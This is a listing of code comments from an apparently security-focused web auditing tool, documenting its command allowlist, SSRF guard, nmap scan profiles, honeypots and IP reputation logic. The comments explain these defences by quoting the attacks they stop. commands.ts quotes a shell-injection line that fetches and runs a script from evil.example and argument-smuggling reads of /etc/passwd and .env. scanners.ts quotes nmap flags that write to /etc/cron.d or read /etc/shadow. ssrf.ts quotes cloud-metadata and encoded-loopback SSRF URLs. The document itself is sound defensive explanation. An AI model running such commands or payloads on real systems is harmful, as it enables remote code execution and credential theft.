// A single overlong line with no newline is a runaway sender, not a log.
```

**Line 151** 

```
// a last line with no trailing newline
```

**Line 153** 

```
// a peer resetting is not our problem
```

**Line 177** 

```
/**
 * Stop the listeners and flush what is buffered, so a shutdown does not drop
 * the lines already accepted. Called from shutdown.ts in the drain, before the
 * database closes - it needs the pool to write the last batch.
 */
```

**Line 195** 

```
// the last accepted lines, before the pool goes away
```

## src/server/03-security/captcha.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.16  CAPTCHA - proving there is a person on the other end
 * ===========================================================================
 *
 *  WHAT PROBLEM THIS ACTUALLY SOLVES, AND WHAT IT DOES NOT
 *    Two endpoints in this application can be abused by a program at a rate
 *    no person could manage:
 *
 *      the public demo audit   every request spends the OWNER'S money with a
 *                              provider. A script can drain a month's budget
 *                              in an afternoon, and the rate limiter only
 *                              decides how long the afternoon takes.
 *
 *      login                   guessing is the attack. Rate limits and
 *                              strikes (3.1) make it slow; they do not make
 *                              it stop, and a distributed attempt spreads
 *                              itself across addresses until it does not
 *                              trip either.
 *
 *    A CAPTCHA is not a defence against a determined attacker. Solving
 *    services exist and cost fractions of a cent. What it removes is the
 *    CHEAP attacker - the scraper, the credential-stuffing list, the bored
 *    script - which is the population that actually shows up to a small
 *    site.
 *
 *    It is therefore a cost control and a nuisance filter, in front of the
 *    real defences, and it is described that way rather than as security.
 *
 *  WHY TURNSTILE
 *    Cloudflare Turnstile is free, has no per-request billing to be surprised
 *    by, and does not make visitors label traffic lights for somebody else's
 *    training set. It sets no third-party tracking cookie, which matters for
 *    a tool whose whole argument is that it does not quietly exfiltrate its
 *    users.
 *
 *    The verification protocol is one POST to Cloudflare with two fields, so
 *    swapping it for hCaptcha later is a URL and a field name.
 *
 *  ===========================================================================
 *  ABSENT BY DEFAULT, AND SILENT
 *  ===========================================================================
 *    No TURNSTILE_SECRET_KEY means no CAPTCHA, and every route behaves exactly
 *    as it did before. This is deliberate and it is not laziness:
 *
 *      - the Kali machine runs offline, and a check that needs Cloudflare
 *        would make the whole product depend on the network to log in;
 *      - the evaluation harness and the test suite must not need an internet
 *        round trip to audit a file;
 *      - most people running this run it for themselves, where there is no
 *        anonymous traffic to filter.
 *
 *    The same pattern as KEV and NVD: enrichment that is off has to be
 *    VISIBLE as off, which is why doctor and the startup banner both report
 *    it rather than leaving the operator to guess.
 *
 *  IT FAILS CLOSED, AND HOW TO RECOVER
 *    If Cloudflare cannot be reached, verification fails and the request is
 *    refused. Failing open would mean an attacker who can block one outbound
 *    request - or simply wait for an outage - turns the check off, which is
 *    the fail-open bug this project already fixed once in its IP guards.
 *
 *    The recovery is deliberate rather than automatic: remove
 *    TURNSTILE_SECRET_KEY from .env and restart. An operator locked out of
 *    their own machine has shell access to that machine, and a switch they
 *    have to throw themselves is a switch an attacker cannot throw for them.
 *
 *  EDIT THIS FILE WHEN
 *    - the CAPTCHA provider changes (VERIFY_URL and the response shape)
 */
```

**Line 77** 

```
/**
 * Cloudflare's verification endpoint.
 *
 * Overridable so the tests can point it at a local server and exercise the
 * real wire format over a real socket, the same argument audit-e2e and the
 * NVD tests make for not hand-stubbing fetch.
 */
```

**Line 90** 

```
/**
 * Short, because a person is waiting.
 *
 * Cloudflare answers in well under a second in practice. Five is generous
 * enough to survive a slow network and short enough that an outage produces
 * a quick refusal rather than a page that appears to have frozen.
 */
```

**Line 99** 

```
/**
 * The secret. NEVER prefixed VITE_.
 *
 * Vite inlines every VITE_ variable into the browser bundle as a string
 * literal. A secret there is not "hard to find", it is PUBLISHED - and this
 * particular secret is the one that decides whether a token is real, so
 * leaking it hands anybody the ability to mint their own.
 */
```

**Line 111** 

```
/**
 * The site key, which is PUBLIC by design - it identifies the widget to
 * Cloudflare and is visible in the page source of every site using one.
 *
 * IT IS STILL NOT A VITE_ VARIABLE, and the reason is not secrecy.
 *   A VITE_ value is frozen into the bundle at BUILD time, so the same build
 *   could not be deployed twice with different keys, and changing it would
 *   mean rebuilding rather than editing .env and restarting. It is served
 *   from /api/runtime instead, which is where this application already tells
 *   the UI how the server is configured (7.5).
 */
```

**Line 126** 

```
/** Configured, and therefore enforced. */
```

**Line 131** 

```
/**
 * Configured badly: a secret with no site key.
 *
 * The widget cannot render without the site key, so no visitor can obtain a
 * token, so every guarded request is refused. That is a locked door with no
 * handle, and it is reported LOUDLY - by the banner, by doctor, and in the
 * refusal itself - rather than quietly disabling the check, which would turn
 * a typo into a silently unprotected demo.
 */
```

**Line 146** 

```
/** Cloudflare's own error codes, for the log. Never shown to the caller. */
```

**Line 151** 

```
/**
 * Ask Cloudflare whether this token is real.
 *
 * THE TOKEN IS SINGLE USE AT CLOUDFLARE'S END. A second verification of the
 * same token returns timeout-or-duplicate, so replaying a captured token
 * does not work and this code does not need its own replay cache. That is a
 * property of the protocol worth knowing rather than reimplementing badly.
 */
```

**Line 168** 

```
// Cloudflare uses the address to score the challenge. It is the address
```

**Line 169** 

```
// the request already came from, so this discloses nothing new.
```

**Line 193** 

```
// Timeout, DNS, TLS, offline. Fails closed - see the header.
```

**Line 203** 

```
/**
 * The token, from a header rather than the body.
 *
 * Every guarded route has a different body shape - inputCode, url, email and
 * password - and threading a captcha field through all of them would put a
 * transport concern inside four unrelated payloads. A header keeps the gate
 * entirely outside the thing being requested.
 *
 * The body is accepted as a fallback because a form post is a perfectly
 * ordinary way to arrive, and refusing one on principle would be a gate that
 * fails for the wrong reason.
 */
```

**Line 244** 

```
// A FAILED CHALLENGE IS NOT A STRIKE, AND A MISSING ONE IS NOT EITHER.
```

**Line 245** 

```
//   People fail these. A widget expires while somebody reads the page, a
```

**Line 246** 

```
//   privacy extension blocks the frame, a phone loses signal mid-submit.
```

**Line 247** 

```
//   Striking on that would ban ordinary visitors for having a slow morning.
```

**Line 248** 

```
//
```

**Line 249** 

```
//   It is logged, because a flood of failures against one address is worth
```

**Line 250** 

```
//   seeing, and 3.1 already reacts to the volume through the rate limiter.
```

**Line 267** 

```
/** Guard every request to this route. Used for login. */
```

**Line 275** 

```
/**
 * Guard only ANONYMOUS demo traffic.
 *
 * WHY AN OPERATOR IS NOT CHALLENGED
 *   They have already proved who they are with a password this server hashed
 *   with argon2id, and they are spending a budget that is their own. Making
 *   them solve a puzzle to audit their own file adds friction to the one
 *   person entitled to be here and removes no risk at all - a session cookie
 *   is a far stronger claim than a challenge token.
 *
 *   allowAnalysis (5.2) has already decided this and set req.isPublic, so
 *   this reads that decision rather than making a second, possibly different
 *   one about who counts as a visitor.
 */
```

**Line 297** 

```
/** One line for the startup banner and for doctor. */
```

## src/server/03-security/circuit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.7  CIRCUIT BREAKER - stop hammering something that is already down
 * ===========================================================================
 *
 *  THE PROBLEM IT SOLVES
 *    When the AI provider goes down, every audit request waits for a 30-second
 *    timeout before failing. A hundred users retrying produces a hundred
 *    connections all sitting there, and the server falls over from the
 *    load of failing.
 *
 *  HOW IT WORKS - three states, like an electrical breaker
 *    CLOSED     Normal. Requests flow through.
 *    OPEN       Three failures in a row. Refuse INSTANTLY for 30 seconds -
 *               no waiting, no connections held.
 *    HALF_OPEN  30 seconds later, let ONE request through as a test. If it
 *               succeeds, close the breaker. If not, open it again.
 *
 *    The half-open state is what makes it self-healing: recovery needs no
 *    human and costs exactly one request to detect.
 *
 *  EDIT THIS FILE WHEN
 *    - CB_THRESHOLD or CB_RESET_MS need tuning
 */
```

**Line 37** 

```
/** May this request proceed? */
```

## src/server/03-security/commands.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.6  COMMAND ALLOWLIST - the most dangerous surface in the app
 * ===========================================================================
 *
 *  THE BUG THAT WAS HERE (BLOCK severity - full remote code execution)
 *    The original guard checked that a command STARTED WITH something on the
 *    allowlist, then passed the whole string to exec(), which runs it through
 *    a shell. This passes the check:
 *
 *        ls -la; curl https://evil.example/x.sh | bash
 *
 *    The shell treats ";" as "and then run this too". The allowlist inspected
 *    the beginning; the shell executed all of it - on a machine holding the
 *    Supabase service-role key and the AI provider key.
 *
 *  THE FIX IS TWO INDEPENDENT HALVES
 *    1. Reject shell metacharacters BEFORE the allowlist runs (below).
 *    2. Run via execFile with an ARGUMENT ARRAY and no shell (7.3), so there
 *       is no shell to inject into even if this list grows carelessly.
 *
 *    Either half alone would stop the attack above. Both are kept because
 *    defence that depends on one check being perfect is not defence.
 *
 *  THE GENERAL RULE
 *    exec() builds a string and hands it to a shell. execFile() hands a
 *    program a list of arguments. Wherever you can choose the second, do -
 *    it is the same principle as parameterised SQL.
 *
 *  ===========================================================================
 *  THE SECOND BUG, FOUND WHEN THIS SURFACE WAS ABOUT TO BE WIDENED
 *  ===========================================================================
 *    The fix above closed shell injection and left argument smuggling wide
 *    open. The check was `t === a || t.startsWith(a + " ")`, so every entry
 *    permitted arbitrary EXTRA arguments:
 *
 *        cat package.json ../../.env      allowed
 *        cat package.json /etc/passwd     allowed
 *        ls -la /root                     allowed
 *        npm audit --registry http://...  allowed
 *
 *    No shell is involved, so the metacharacter check never fires and
 *    execFile happily passes the extra arguments to a program delighted to
 *    accept them. `cat` with a second filename is an arbitrary file read of
 *    the machine holding QWEN_API_KEY and DATABASE_URL.
 *
 *    It had not bitten anybody because CLI_EXECUTION_ENABLED is off by
 *    default and the route is operator-only. It was found while turning that
 *    flag ON, which is the moment a dormant hole stops being dormant.
 *
 *    THE FIX IS EXACT MATCHING. Every entry below is a complete command, so
 *    there is nothing for an extra argument to attach to. A command that
 *    genuinely needs a variable part does not belong here at all - see 3.14,
 *    where the server owns the whole argument vector and the caller picks
 *    from a fixed set of profiles.
 *
 *  EDIT THIS FILE WHEN
 *    - you want to permit another fixed command (add it in full, exactly)
 */
```

**Line 84** 

```
/** Anything that could change how a shell parses the string. */
```

## src/server/03-security/compare.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.4  CONSTANT-TIME COMPARE - do not leak a secret through a stopwatch
 * ===========================================================================
 *
 *  THE ATTACK (timing attack)
 *    Comparing strings with === stops at the first character that differs. So
 *    checking a guess against the real secret takes microscopically longer for
 *    every character you got right. Measure enough attempts and you can
 *    recover the secret one character at a time.
 *
 *  THE SUBTLE BUG THIS FIXES
 *    crypto.timingSafeEqual compares in constant time, but THROWS when the two
 *    buffers differ in length. A bare try/catch around it returns instantly on
 *    a length mismatch - which leaks the length through the fast path.
 *
 *    Hashing both sides first gives two digests that are always exactly 32
 *    bytes, so the comparison never throws and never leaks.
 *
 *  USED BY
 *    7.4 routes/webhook.ts (HMAC signature), 7.6 routes/events.ts (passphrase)
 */
```

## src/server/03-security/crowdsec.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.2  CROWDSEC - ask a shared threat feed about an address
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Optionally checks an IP against CrowdSec's community threat intelligence.
 *    Answers are cached for an hour so a busy attacker costs one lookup.
 *
 *  WHY IT FAILS OPEN - AND WHY IT LOGS
 *    If the feed is unreachable, this returns "not blocked" and lets the
 *    request through. A threat-intel outage must not take the whole app down.
 *
 *    But it used to do that SILENTLY, which is worse than having no control at
 *    all: a security control that is quietly off looks exactly like one that
 *    is on and finding nothing. Every failure is now logged as
 *    CROWDSEC_UNAVAILABLE, so a disabled control is a visible one.
 *
 *  EDIT THIS FILE WHEN
 *    - you switch threat-intel providers
 *    - you decide to fail CLOSED instead (think hard first)
 */
```

**Line 33** 

```
// not configured - not an error
```

## src/server/03-security/honeypot.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.8  HONEYPOTS - paths only an attacker would ever request
 * ===========================================================================
 *
 *  THE IDEA
 *    No legitimate visitor asks for /wp-admin on a React app, or for /.env, or
 *    for /.git/config. Requesting one is not a mistake - it is someone probing
 *    for a known weakness. So these paths return a plausible-looking response
 *    and block the caller immediately. No strikes, no second chance.
 *
 *  THE BUG THIS LIST CAUSED
 *    /api/config is on this list. When a real runtime-config endpoint was
 *    added at that exact path, every legitimate visitor got auto-blocked on
 *    page load. The endpoint was renamed /api/runtime (7.5).
 *
 *    The lesson generalises: whenever you add a defensive list, check that
 *    your own routes are not on it.
 *
 *  EDIT THIS FILE WHEN
 *    - you add a trap. Check first that nothing real serves that path.
 */
```

**Line 25** 

```
// Admin panels
```

**Line 27** 

```
// Secrets and configuration
```

**Line 32** 

```
// WordPress and PHP - never present here, always probed for
```

**Line 35** 

```
// Plausible-looking API paths
```

**Line 39** 

```
// Framework internals that leak configuration
```

## src/server/03-security/reputation.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.1  IP REPUTATION - strikes, and the block list they lead to
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Tracks suspicious-but-not-fatal behaviour per address. Three strikes and
 *    the address is blocked for an hour.
 *
 *  WHY STRIKES RATHER THAN INSTANT BLOCKS
 *    Some signals are damning on their own (touching a honeypot - 3.7) and
 *    earn an immediate block. Others are merely odd - one bad token, one
 *    rate-limit trip - and a single instance of them proves nothing. Strikes
 *    let those accumulate into a decision instead of punishing a typo.
 *
 *  THE SCALE NOTE THIS FILE USED TO CARRY, NOW ACTED ON
 *    "These Maps live in THIS process's memory, so blocks and strikes are
 *     per-instance and vanish on restart. Behind a load balancer, an attacker
 *     blocked on one instance is unblocked on the next."
 *
 *    Both are now false when DATABASE_URL is set. State lives in
 *    origin_reputation (migration 040), so a block survives a deploy and is
 *    seen by every instance at once.
 *
 *  THE SEAM
 *    No database configured -> the Maps below, exactly as before.
 *    Database configured    -> PostgreSQL.
 *
 *    Rolling back is unsetting one environment variable, not a deploy. That
 *    is the whole reason the old code is kept rather than deleted.
 *
 *  WHY THE INCREMENT IS ONE STATEMENT
 *    Read-then-write would let two simultaneous strikes both read 2 and both
 *    write 3, so an address earning its third strike would sit at three for
 *    ever. The upsert increments and returns the new value in one statement,
 *    with no gap for a second request to slip into. Same idea as the budget
 *    (6.2) and the throttle (4.3): never separate a check from the action it
 *    authorises.
 *
 *  EDIT THIS FILE WHEN
 *    - STRIKE_LIMIT or BLOCK_TTL need tuning
 *    - blocking needs a different backing store
 */
```

**Line 52** 

```
// one hour
```

**Line 54** 

```
/**
 * The machine talking to itself, in every form the socket reports it.
 *
 *  WHY LOOPBACK IS EXEMPT IN DEVELOPMENT, AND ONLY THERE
 *    Under `npm run dev` the only client is the operator at their own
 *    keyboard. A burst of "Audit all" tripped the rate limiter three times and
 *    auto-blocked 127.0.0.1 for an hour - persisted to the database, so a
 *    restart did not clear it - locking the owner out of their own tool with a
 *    symptom ("the model stopped working") that pointed nowhere near the cause.
 *
 *    It is NOT exempt in production. Behind a reverse proxy with trust-proxy
 *    misconfigured, EVERY request can arrive as 127.0.0.1, and a blanket
 *    loopback pass there would switch the defence off for the whole internet.
 *    Keyed to IS_DEVELOPMENT (exactly NODE_ENV=development), so tests - which
 *    run as NODE_ENV=test - keep the production behaviour.
 */
```

**Line 75** 

```
/** Block an address outright. Used for signals that need no second opinion. */
```

**Line 83** 

```
// The in-memory copy is written EVEN WHEN a database is configured. It is
```

**Line 84** 

```
// the fast path for isBlocked() below, and it means a block takes effect on
```

**Line 85** 

```
// this instance the instant it is decided rather than one round trip later.
```

**Line 103** 

```
// The in-memory block above still holds on this instance, so the caller
```

**Line 104** 

```
// is refused either way. What is lost is durability, and that is worth a
```

**Line 105** 

```
// loud line rather than a failed request.
```

**Line 113** 

```
/**
 * Record one suspicious act. The third one blocks the address.
 *
 * WHY THIS RETURNS void DESPITE DOING ASYNCHRONOUS WORK
 *   Nothing awaits a strike. It is called from error paths all over the tree,
 *   several of them synchronous, and none of them changes what it does based
 *   on the resulting count. Keeping the signature synchronous meant this
 *   change touched no caller at all.
 *
 *   The asynchronous work is wrapped so a failure is reported and dropped
 *   rather than becoming an unhandled rejection, which in modern Node would
 *   crash the process - a database hiccup taking down the server through the
 *   STRIKE COUNTER would be an unfortunate way to learn this.
 */
```

**Line 128** 

```
// The operator's own machine in dev: log it, never count it (see isDevLoopback).
```

**Line 163** 

```
/**
 * Is this address currently blocked?
 *
 * WHY THIS ONE IS async WHEN THE OTHERS ARE NOT
 *   strike() and blockIP() RECORD something. This DECIDES something - it is
 *   the gate in front of every request - so its answer has to be correct
 *   before the request proceeds. Fire-and-forget is fine for a fact; it is
 *   not fine for a verdict.
 *
 *   Only ipGuard (4.2) calls it, and that was already an async middleware, so
 *   awaiting it changed one line.
 *
 * WHY EXPIRY IS LAZY
 *   Checked on read rather than swept on a timer. No background job, and an
 *   expired bar simply stops matching - `barred_until > now()` is evaluated
 *   by the database, so there is no clock skew between instances to reason
 *   about.
 *
 * WHY A DATABASE FAILURE FAILS OPEN HERE, AND WHY THAT IS DEFENSIBLE
 *   If the query throws, this returns false and the request proceeds.
 *
 *   Failing CLOSED would be the reflex, and it would mean a database blip
 *   locks out every user of the service, including the operator trying to fix
 *   it - a self-inflicted outage triggered by exactly the moment things are
 *   already going wrong.
 *
 *   The cost of failing open is bounded: the in-memory map below is checked
 *   first and is unaffected by the database, so an address blocked by THIS
 *   instance stays blocked regardless. What is lost is the shared view, for
 *   as long as the outage lasts. That is a smaller harm than the alternative,
 *   and it is a decision rather than an oversight.
 */
```

**Line 196** 

```
// Dev loopback is never barred - including by a block persisted BEFORE this
```

**Line 197** 

```
// exemption existed, so pulling the fix and restarting frees a locked-out
```

**Line 198** 

```
// operator without hand-editing the database.
```

**Line 201** 

```
// Fast path, and the fallback that makes failing open safe.
```

**Line 227** 

```
/** How many addresses are blocked right now. For the dashboard (7.6). */
```

**Line 243** 

```
/** Forget everything held in this process. For tests only. */
```

## src/server/03-security/scanners.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.14  SCANNERS - fixed profiles, never caller-supplied flags
 * ===========================================================================
 *
 *  WHY THE COMMAND ALLOWLIST MODEL COULD NOT BE EXTENDED TO NMAP
 *    3.6 permits a command when it matches an allowlisted prefix. That was
 *    already weaker than it looked - `cat package.json` permitted
 *    `cat package.json ../../.env`, an arbitrary file read of the machine
 *    holding the provider key - and 3.6 has since been narrowed to exact
 *    matches because of it.
 *
 *    For nmap the same model is not weak, it is unusable. Its own flags are
 *    the exploit:
 *
 *      -oN /etc/cron.d/x     write attacker-chosen content to any path
 *      --script <anything>   run NSE, which is a Lua engine
 *      --script-args         pass arguments into that engine
 *      -iL /etc/shadow       read a file and treat its lines as targets
 *
 *    No amount of prefix matching survives that, because every one of these
 *    is a legitimate nmap invocation. The tool IS a scripting host.
 *
 *  ===========================================================================
 *  SO THE CALLER NEVER SUPPLIES A FLAG
 *  ===========================================================================
 *    A request names a TOOL and a PROFILE. The server owns the argument
 *    vector completely and builds it from a fixed template with exactly one
 *    substitution: the target, which 3.13 has already validated as a single
 *    host on a permitted network.
 *
 *    The set of commands this machine can run is therefore finite, small, and
 *    listable - it is the cartesian product of the tools and profiles below.
 *    That is a property you can state in a report and a reader can check,
 *    which "we validate the input carefully" is not.
 *
 *  WHAT IS DELIBERATELY ABSENT
 *    No profile writes a file. Output is read from stdout, so a scan cannot
 *    leave anything behind on the host. No profile enables NSE. Nothing here
 *    needs root: -sS and -O are omitted precisely because needing root would
 *    invite somebody to run the whole server as root to make a scan work.
 *
 *  EDIT THIS FILE WHEN
 *    - a profile is added (add the template AND a test for its argv)
 */
```

**Line 49** 

```
/** One sentence, shown in the interface. */
```

**Line 51** 

```
/**
   * The argument vector, with "TARGET" replaced by the validated host.
   *
   * A template rather than a function so it can be read, reviewed and printed
   * in full. A function that assembles arguments is a function somebody can
   * make assemble other arguments.
   */
```

**Line 59** 

```
/** Seconds. A scan that runs longer than this is killed. */
```

**Line 65** 

```
/** The binary, resolved on PATH by execFile. Never a shell string. */
```

**Line 80** 

```
// -sn is a host discovery sweep with no port scan. The cheapest
```

**Line 81** 

```
// question, and the right first one.
```

**Line 88** 

```
// -sT is a full TCP connect scan, which needs no privileges. -sS
```

**Line 89** 

```
// would be faster and needs root, and needing root is how a server
```

**Line 90** 

```
// ends up running as root.
```

**Line 110** 

```
// -ask no stops it trying to phone home about updates, which would
```

**Line 111** 

```
// otherwise make an offline scan hang.
```

**Line 130** 

```
/**
 * The exact argument vector for a scan.
 *
 * THE TARGET IS SUBSTITUTED, NEVER CONCATENATED. It becomes one element of an
 * array handed to execFile, so a target containing a space, a semicolon or a
 * flag-looking string is one argument the tool will reject rather than
 * anything a shell or a parser could act on. 3.13 has already refused it
 * anyway; this is the second lock.
 */
```

**Line 143** 

```
/** Every command this machine can run, for the operator to read. */
```

## src/server/03-security/ssrf.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.3  SSRF GUARD - stop the server fetching private addresses on request
 * ===========================================================================
 *
 *  THE ATTACK (Server-Side Request Forgery)
 *    You cannot reach a company's internal network. Their server can. So you
 *    ask their server to fetch a URL for you, and point it inward. The classic
 *    target is http://169.254.169.254/ - the cloud metadata service, which
 *    hands out the machine's cloud credentials to anything asking from inside.
 *
 *  WHY STRING MATCHING IS NOT ENOUGH
 *    The original guard compared hostnames against a blocklist. Three ways past
 *    it, all of which this module closes:
 *
 *      1. Encode the address     http://2130706433/  IS 127.0.0.1
 *      2. Point DNS inward       a public name resolving to a private address
 *      3. Redirect after check   public URL -> 302 -> 169.254.169.254
 *
 *    So: resolve the name to an actual address and judge THAT (2.3.2), and
 *    re-run the check on every redirect hop (3.3.3).
 *
 *  USED BY
 *    7.2 routes/url-scan.ts
 *
 *  EDIT THIS FILE WHEN
 *    - a new address range must be blocked or allowed
 *    - the redirect hop limit needs changing
 */
```

**Line 32** 

```
// ---------------------------------------------------------------------------
```

**Line 33** 

```
// 3.3.1  Is this address one we must never fetch?
```

**Line 34** 

```
// ---------------------------------------------------------------------------
```

**Line 41** 

```
// loopback
```

**Line 42** 

```
// unspecified
```

**Line 43** 

```
// unique local  fc00::/7
```

**Line 44** 

```
// link-local    fe80::/10
```

**Line 50** 

```
// unparseable - refuse rather than guess
```

**Line 54** 

```
// loopback
```

**Line 55** 

```
// private
```

**Line 56** 

```
// private
```

**Line 57** 

```
// private
```

**Line 58** 

```
// link-local, incl. metadata 169.254.169.254
```

**Line 59** 

```
// carrier-grade NAT
```

**Line 60** 

```
// multicast / reserved
```

**Line 64** 

```
// ---------------------------------------------------------------------------
```

**Line 65** 

```
// 3.3.2  Resolve the name, then judge the address
```

**Line 66** 

```
// ---------------------------------------------------------------------------
```

**Line 79** 

```
// ---------------------------------------------------------------------------
```

**Line 80** 

```
// 3.3.3  Follow redirects by hand, checking each hop
```

**Line 81** 

```
// ---------------------------------------------------------------------------
```

**Line 82** 

```
// fetch() follows redirects itself, so a public URL can still land on an
```

**Line 83** 

```
// internal one with nobody looking. redirect:"manual" hands the 3xx back so
```

**Line 84** 

```
// each destination can be revalidated before it is requested.
```

## src/server/03-security/targets.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.13  SCAN TARGETS - what this machine is permitted to point a scanner at
 * ===========================================================================
 *
 *  THIS IS A LEGAL BOUNDARY BEFORE IT IS A TECHNICAL ONE
 *    Port scanning a host you do not own or have written permission to test
 *    is, depending on jurisdiction, unauthorised access to a computer system.
 *    In the UK that is the Computer Misuse Act 1990; in the US the CFAA. It
 *    is not a grey area that good intentions resolve, and "I was testing my
 *    coursework" is not a defence anybody wants to rely on.
 *
 *    So the default is that NOTHING outside your own network can be scanned.
 *    Reaching the wider internet takes a deliberate entry in
 *    SCAN_ALLOWED_TARGETS, which is a sentence somebody has to write down
 *    rather than a checkbox they can click past.
 *
 *  WHY A TYPO SHOULD NOT BE ABLE TO DO THIS
 *    The realistic failure is not malice. It is 192.168.1.1 typed as
 *    19.216.8.1, which belongs to somebody else and is scanned before anybody
 *    notices. An allowlist catches that; an "are you sure?" dialog does not.
 *
 *  ===========================================================================
 *  WHY HOSTNAMES ARE RESOLVED AND EVERY ANSWER CHECKED
 *  ===========================================================================
 *    A hostname is not a target, it is a question whose answer can change.
 *    "myserver.local" may resolve to a private address today and a public one
 *    tomorrow, and a name under somebody else's control can point wherever
 *    they like - which is the same trick that makes SSRF work.
 *
 *    So a hostname is resolved and EVERY address it returns is checked. One
 *    public answer among four private ones refuses the whole target, because
 *    a scanner handed a name will use whichever address it resolves for
 *    itself.
 *
 *  EDIT THIS FILE WHEN
 *    - a range needs permanently blocking (add it to NEVER)
 */
```

**Line 45** 

```
/** A sentence for the operator, not a code. */
```

**Line 47** 

```
/** What the name resolved to, when it was a name. */
```

**Line 51** 

```
/** Parse "a.b.c.d/nn" into a matcher. IPv4 only; IPv6 ranges are handled below. */
```

**Line 61** 

```
// A /0 mask cannot be produced by shifting 32 bits in JavaScript, which
```

**Line 62** 

```
// shifts modulo 32 and would yield 0xFFFFFFFF - the opposite of the
```

**Line 63** 

```
// intended "match everything".
```

**Line 68** 

```
/**
 * Ranges that are never scannable, whatever the configuration says.
 *
 * These are not "public" so a private-address check would wave them through,
 * and each is a way to make the machine attack itself or its own platform.
 */
```

**Line 75** 

```
// CLOUD METADATA. The single most valuable target on any hosted machine:
```

**Line 76** 

```
// it serves credentials to anything that can reach it, with no
```

**Line 77** 

```
// authentication, and it is link-local so it looks "internal".
```

**Line 80** 

```
// Not a host. Depending on the stack it means "every local address".
```

**Line 82** 

```
// Multicast and reserved. Scanning these sprays traffic across a network.
```

**Line 87** 

```
/** Ranges scannable without any configuration: your own network. */
```

**Line 97** 

```
// Loopback and unique-local. Everything else in v6 is treated as public,
```

**Line 98** 

```
// which is the safe direction to be wrong in.
```

**Line 110** 

```
/**
 * The operator's explicit permission list.
 *
 * Entries may be a hostname, an address, or a CIDR. This is where a lab range
 * or a VPS you own goes - deliberately in the environment file rather than in
 * the interface, so granting it is an edit somebody makes on purpose.
 */
```

**Line 130** 

```
/**
 * Shape check before anything is resolved.
 *
 * Rejects the ranges and wildcards nmap accepts - "192.168.1.0/24" is a
 * legitimate nmap target and an illegitimate one here, because the point of
 * this file is that a human named a host on purpose.
 */
```

**Line 139** 

```
// A hostname: letters, digits, hyphens and dots. No slashes (CIDR), no
```

**Line 140** 

```
// commas or dashes between octets (nmap ranges), no spaces.
```

**Line 164** 

```
// Resolve first, then judge. A name is a question, and the answer is what a
```

**Line 165** 

```
// scanner will actually send packets to.
```

**Line 185** 

```
// NEVER wins over the allowlist. An operator cannot opt into scanning the
```

**Line 186** 

```
// metadata service by naming it, because the reason it is blocked is not
```

**Line 187** 

```
// about permission.
```

**Line 205** 

```
// EVERY address must pass, not merely one. A scanner given a name picks an
```

**Line 206** 

```
// address itself, so a single public answer makes the whole target unsafe.
```

## src/server/03-security/threats.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.5  THREAT SIGNATURES - notice a nasty payload, but do not refuse it
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Scans an incoming payload for patterns that look like attack strings and
 *    returns their labels.
 *
 *  WHY IT DOES NOT BLOCK - THIS IS THE IMPORTANT PART
 *    Sentinel is a security auditor. Its users are SUPPOSED to paste code
 *    containing SQL injection, XSS and command injection - that is the whole
 *    product. Blocking on these patterns would break the app's core use case.
 *
 *    So the result is logged, never enforced. It exists so an operator can see
 *    "someone submitted something that looked like an attack" in the SIEM feed
 *    and judge for themselves.
 *
 *  BIG-O NOTE
 *    O(n) in payload length for well-behaved patterns. Regex backtracking can
 *    be O(2^n) in theory; mitigated here because the patterns are simple and
 *    bounded ({0,20}, {0,80}) and the payload itself is capped (1.2.2).
 *
 *  EDIT THIS FILE WHEN
 *    - you want to recognise another attack shape (add to THREAT_SIGNATURES)
 */
```

**Line 39** 

```
//i },
```

## src/server/04-http/cors.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.5  CORS - which websites may call this API from a browser
 * ===========================================================================
 *
 *  THE COMMON MISUNDERSTANDING
 *    CORS does not protect your server. Anyone can call your API with curl,
 *    and no header changes that. CORS protects your USERS: it stops a
 *    malicious page at evil.example reading responses from your API using the
 *    visitor's logged-in session.
 *
 *    The browser enforces it. The server only states the policy.
 *
 *  WHY Expose-Headers IS HERE
 *    A browser hides every custom response header from JavaScript unless the
 *    server names it. The audit route returns cost and token counts in
 *    headers (7.1), so without this list the front end would receive them and
 *    be unable to read them - a genuinely baffling bug to debug.
 *
 *  EDIT THIS FILE WHEN
 *    - you deploy to a new origin (set ALLOWED_ORIGIN, do not edit this list)
 *    - you add a custom X- response header the UI must read
 */
```

**Line 49** 

```
// Tell caches this response varies by Origin, or one visitor's allowed
```

**Line 50** 

```
// response could be served to a visitor from a different origin.
```

**Line 58** 

```
// A preflight asks permission and expects no body.
```

## src/server/04-http/express.d.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.0  REQUEST TYPE AUGMENTATION - stop casting to `any`
 * ===========================================================================
 *
 *  WHAT THIS FIXES
 *    Middleware attaches things to the request object: a request id (4.1), the
 *    resolved user and whether they are a demo visitor (5.2). Express's own
 *    Request type knows nothing about those, so every read used to be written
 *    `(req as any).user`.
 *
 *  WHY THAT WAS WORTH FIXING
 *    `as any` disables type checking at exactly the point where it matters
 *    most. `(req as any).isPublic` and `(req as any).ispublic` both compile;
 *    one of them is always undefined, which is FALSY, which silently means
 *    "this is an operator". A typo in an auth check is the worst class of
 *    silent bug, and `any` is what makes it silent.
 *
 *  HOW IT WORKS
 *    TypeScript's declaration merging: re-open Express's own namespace and add
 *    fields to its Request interface. Every `req.user` in the codebase is now
 *    checked, and a typo is a compile error.
 *
 *  EDIT THIS FILE WHEN
